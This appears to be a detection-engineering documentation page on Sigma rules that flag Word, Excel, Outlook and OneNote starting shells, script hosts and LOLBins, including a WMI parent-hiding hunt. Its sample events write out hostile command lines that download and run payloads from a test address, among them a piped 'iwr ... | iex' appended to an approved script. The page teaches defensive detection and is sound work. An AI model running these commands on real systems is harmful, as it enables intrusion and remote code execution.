---
icon: hunt
title: Office child processes
description: Catch Word, Excel and Outlook starting script hosts and LOLBins, and the indirect launches red teams use to hide the parent.
badges: ["T1204.002", "T1566.001", "filters"]
attack: ["T1204.002", "T1566.001", "T1218"]
---

> [!TIP] Do this
> 1. Alert when Word, Excel, PowerPoint, OneNote or Outlook starts a shell, script host or LOLBin, and match the child on `OriginalFileName` as well as its path.
> 2. Exclude the few macros your business depends on with an exact command line in a [filter file](/docs/pipelines/filters), never with `contains`.
> 3. Turn on the Defender attack surface reduction rule that blocks Office child processes, and keep this rule for the hosts where it only audits.

## Office as a parent process

A phishing document still needs to run something, and the cheapest way to do that from a macro is `Shell` or `CreateObject("WScript.Shell").Run`. Both make the Office process the parent of whatever runs next, so `WINWORD.EXE` starting `powershell.exe` is one of the few process trees that almost never happens on a normal working day. That rarity earns this rule a high severity on most estates, and red teams put a lot of effort into breaking the parent link.

| Operator's launch method | Parent of the payload | What still catches it |
| --- | --- | --- |
| `Shell "powershell -enc ..."` from VBA | `WINWORD.EXE` | This page's rule |
| A renamed copy of `rundll32.exe` in `%APPDATA%` | `WINWORD.EXE` | `OriginalFileName` in the fixed rule |
| `GetObject("winmgmts:").Get("Win32_Process").Create` | `WmiPrvSE.exe` | The [WMI execution](/docs/deeper/wmi-execution) rule |
| COM `ShellWindows` or `ShellBrowserWindow` | `explorer.exe` | Office loading the WMI or COM scripting DLLs, as a hunt |
| An XLL add-in or a DLL loaded in process | None, the code runs inside Excel | Image loads and network connections from `EXCEL.EXE` |

The first two rows are the ones a commodity loader uses, and they are what this page's rule covers. The last three are what a red team switches to once they have seen your rule fire in an earlier exercise. The WMI row comes before anything else, because it is a one-line change to the macro and the parent it produces is easy to alert on.

## The broken rule

This is a cut-down [Suspicious Microsoft Office Child Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_susp_child_processes.yml), with the parent list trimmed to the three apps most teams think of first.

```sigma live targets="splunk,esql@ecs_windows,kusto@microsoft_xdr" focus="7-11"
title: Office application starts a script host or LOLBin
logsource:
  product: windows
  category: process_creation
detection:
  selection_parent:
    ParentImage|endswith:
      - '\WINWORD.EXE'
      - '\EXCEL.EXE'
      - '\POWERPNT.EXE'
  selection_child:
    Image|endswith:
      - '\cmd.exe'
      - '\powershell.exe'
      - '\mshta.exe'
      - '\rundll32.exe'
      - '\regsvr32.exe'
      - '\wscript.exe'
      - '\cscript.exe'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "A macro in an invoice document starts an encoded PowerShell download cradle", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "CommandLine": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"},
  {"_expect": true, "_note": "An Excel 4.0 macro runs a batch command", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "Image": "C:\\Windows\\System32\\cmd.exe", "OriginalFileName": "Cmd.Exe", "CommandLine": "cmd.exe /c curl -o %TEMP%\\a.dll http://203.0.113.15/a.dll"},
  {"_expect": true, "_note": "An attachment preview in Outlook launches an HTA from a remote server", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "Image": "C:\\Windows\\System32\\mshta.exe", "OriginalFileName": "MSHTA.EXE", "CommandLine": "mshta.exe http://203.0.113.15/invoice.hta"},
  {"_expect": true, "_note": "A macro drops a renamed copy of rundll32 into AppData and runs a DLL with it", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Users\\alice\\AppData\\Roaming\\Contoso\\update.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "update.exe C:\\Users\\alice\\AppData\\Roaming\\Contoso\\a.dll,DllRegisterServer"},
  {"_expect": false, "_note": "Word starts the 64-bit print helper when a user prints", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\splwow64.exe", "OriginalFileName": "splwow64.exe", "CommandLine": "splwow64.exe 12288"}
]
```

Two of the attacks get through. Before reading on, try to change the rule so that the Outlook launch and the renamed `rundll32.exe` both match, without matching the print helper.

## The fixed rule

Outlook belongs in the parent list, along with OneNote, which became the favourite carrier in early 2023 when macros from the internet were blocked by default. The renamed binary is caught by `OriginalFileName`, which comes from the file's version resource and survives a rename. The [renamed binaries](/docs/deeper/renamed) page covers why that field is worth adding to every LOLBin rule.

Contoso's finance team has one workbook whose macro runs a month-end PowerShell script installed under `C:\Program Files\Contoso\Finance`. The filter excludes that exact command line. An attacker who can reproduce it character for character would be running the finance team's own script, and only an administrator can change that script.

```sigma live targets="splunk,esql@ecs_windows,kusto@microsoft_xdr" focus="8-14,16-34"
title: Office application starts a script host or LOLBin
id: 4c1e8a2f-6b3d-4e7a-9f05-8d2c7b6a1e93
logsource:
  product: windows
  category: process_creation
detection:
  selection_parent:
    ParentImage|endswith:
      - '\WINWORD.EXE'
      - '\EXCEL.EXE'
      - '\POWERPNT.EXE'
      - '\OUTLOOK.EXE'
      - '\ONENOTE.EXE'
      - '\MSACCESS.EXE'
  selection_child:
    - Image|endswith:
        - '\cmd.exe'
        - '\powershell.exe'
        - '\pwsh.exe'
        - '\mshta.exe'
        - '\rundll32.exe'
        - '\regsvr32.exe'
        - '\wscript.exe'
        - '\cscript.exe'
        - '\msiexec.exe'
    - OriginalFileName:
        - 'Cmd.Exe'
        - 'PowerShell.EXE'
        - 'MSHTA.EXE'
        - 'RUNDLL32.EXE'
        - 'REGSVR32.EXE'
        - 'wscript.exe'
        - 'cscript.exe'
        - 'msiexec.exe'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "A macro in an invoice document starts an encoded PowerShell download cradle", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "CommandLine": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"},
  {"_expect": true, "_note": "An Excel 4.0 macro runs a batch command", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "Image": "C:\\Windows\\System32\\cmd.exe", "OriginalFileName": "Cmd.Exe", "CommandLine": "cmd.exe /c curl -o %TEMP%\\a.dll http://203.0.113.15/a.dll"},
  {"_expect": true, "_note": "An attachment preview in Outlook launches an HTA from a remote server", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "Image": "C:\\Windows\\System32\\mshta.exe", "OriginalFileName": "MSHTA.EXE", "CommandLine": "mshta.exe http://203.0.113.15/invoice.hta"},
  {"_expect": true, "_note": "A macro drops a renamed copy of rundll32 into AppData and runs a DLL with it", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Users\\alice\\AppData\\Roaming\\Contoso\\update.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "update.exe C:\\Users\\alice\\AppData\\Roaming\\Contoso\\a.dll,DllRegisterServer"},
  {"_expect": true, "_note": "A OneNote attachment runs an embedded batch file", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\ONENOTE.EXE", "Image": "C:\\Windows\\System32\\cmd.exe", "OriginalFileName": "Cmd.Exe", "CommandLine": "cmd.exe /c \"C:\\Users\\alice\\AppData\\Local\\Temp\\OneNote\\16.0\\Exported\\{A1B2}\\NT\\0\\open.bat\""},
  {"_expect": false, "_note": "Word starts the 64-bit print helper when a user prints", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\splwow64.exe", "OriginalFileName": "splwow64.exe", "CommandLine": "splwow64.exe 12288"},
  {"_expect": false, "_note": "The finance month-end workbook runs its approved PowerShell script", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "CommandLine": "powershell.exe -NoProfile -File \"C:\\Program Files\\Contoso\\Finance\\month-end.ps1\""},
  {"_expect": true, "_note": "An attacker appends their own command to the approved script's command line", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "CommandLine": "powershell.exe -NoProfile -File \"C:\\Program Files\\Contoso\\Finance\\month-end.ps1\"; iwr http://203.0.113.15/b.ps1 | iex"}
]
```
```yaml filter focus="8-10"
title: Contoso finance month-end workbook
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 4c1e8a2f-6b3d-4e7a-9f05-8d2c7b6a1e93 # Office application starts a script host or LOLBin
  selection:
    ParentImage|endswith: '\EXCEL.EXE'
    CommandLine: 'powershell.exe -NoProfile -File "C:\Program Files\Contoso\Finance\month-end.ps1"'
  condition: not selection
```

The attacker who appends a second command to the approved one still fires, because the filter compares the whole command line instead of looking for the script name inside it.

## Hiding the parent with WMI

A red team that has been caught by this rule once will move the launch into WMI, because `Win32_Process.Create` hands the new process to `WmiPrvSE.exe` and the Office parent disappears from the process tree. The child then shows up in the [WMI execution](/docs/deeper/wmi-execution) rule instead, so make sure that rule covers script hosts as well as `cmd.exe`.

To tie the launch back to the document, hunt for Office loading the WMI scripting library. SigmaHQ deprecated its rule for this, [Windows Management Instrumentation DLL Loaded Via Microsoft Word](https://github.com/SigmaHQ/sigma/blob/master/deprecated/windows/image_load_susp_winword_wmidll_load.yml), because add-ins and Office telemetry load these DLLs too. Run it as a weekly hunt over `wbemdisp.dll`, the scripting interface a macro needs for `GetObject("winmgmts:")`, and join the hits to `WmiPrvSE.exe` children on the same host within a minute.

```sigma live targets="splunk,esql@ecs_windows" focus="7-13"
title: Office loads the WMI scripting library
logsource:
  product: windows
  category: image_load
detection:
  selection:
    Image|endswith:
      - '\WINWORD.EXE'
      - '\EXCEL.EXE'
      - '\POWERPNT.EXE'
      - '\OUTLOOK.EXE'
    ImageLoaded|endswith: '\wbemdisp.dll'
  condition: selection
level: low
```
```json events
[
  {"_expect": true, "_note": "A macro calls GetObject winmgmts to start a process through WMI", "Image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "ImageLoaded": "C:\\Windows\\System32\\wbem\\wbemdisp.dll"},
  {"_expect": false, "_note": "Word loads its spelling library", "Image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "ImageLoaded": "C:\\Program Files\\Common Files\\microsoft shared\\Proof\\mssp7en.dll"}
]
```

Image loads are expensive to collect, and many Sysmon configurations only log them for a short list of processes. If yours does not include the Office binaries, this hunt cannot run, and the WMI rule is your only coverage.

## Severity and blocking

The fixed rule stays at high and goes to a person. On a typical estate it fires a few times a month, and each hit is either a phishing document or a business macro the security team should know about. Microsoft's attack surface reduction rule "Block all Office applications from creating child processes" stops the same tree before it runs, so where it is in block mode this rule becomes a check that the block is still on. Where it only audits, which is common on finance and legal machines with old workbooks, this rule is the control.

Since Microsoft blocked macros in files from the internet, many phishing campaigns moved to disk images and shortcut files, which never start Office. [ISO and LNK delivery](/docs/deeper/iso-lnk-delivery) covers that route.

## References

- [SigmaHQ: Suspicious Microsoft Office Child Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_susp_child_processes.yml)
- [SigmaHQ: Suspicious Outlook Child Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_outlook_susp_child_processes.yml)
- [SigmaHQ: Windows Management Instrumentation DLL Loaded Via Microsoft Word](https://github.com/SigmaHQ/sigma/blob/master/deprecated/windows/image_load_susp_winword_wmidll_load.yml)
- [Microsoft: Attack surface reduction rules reference](https://learn.microsoft.com/en-us/defender-endpoint/attack-surface-reduction-rules-reference)
- [ATT&CK T1204.002: Malicious File](https://attack.mitre.org/techniques/T1204/002/)
- [ATT&CK T1566.001: Spearphishing Attachment](https://attack.mitre.org/techniques/T1566/001/)
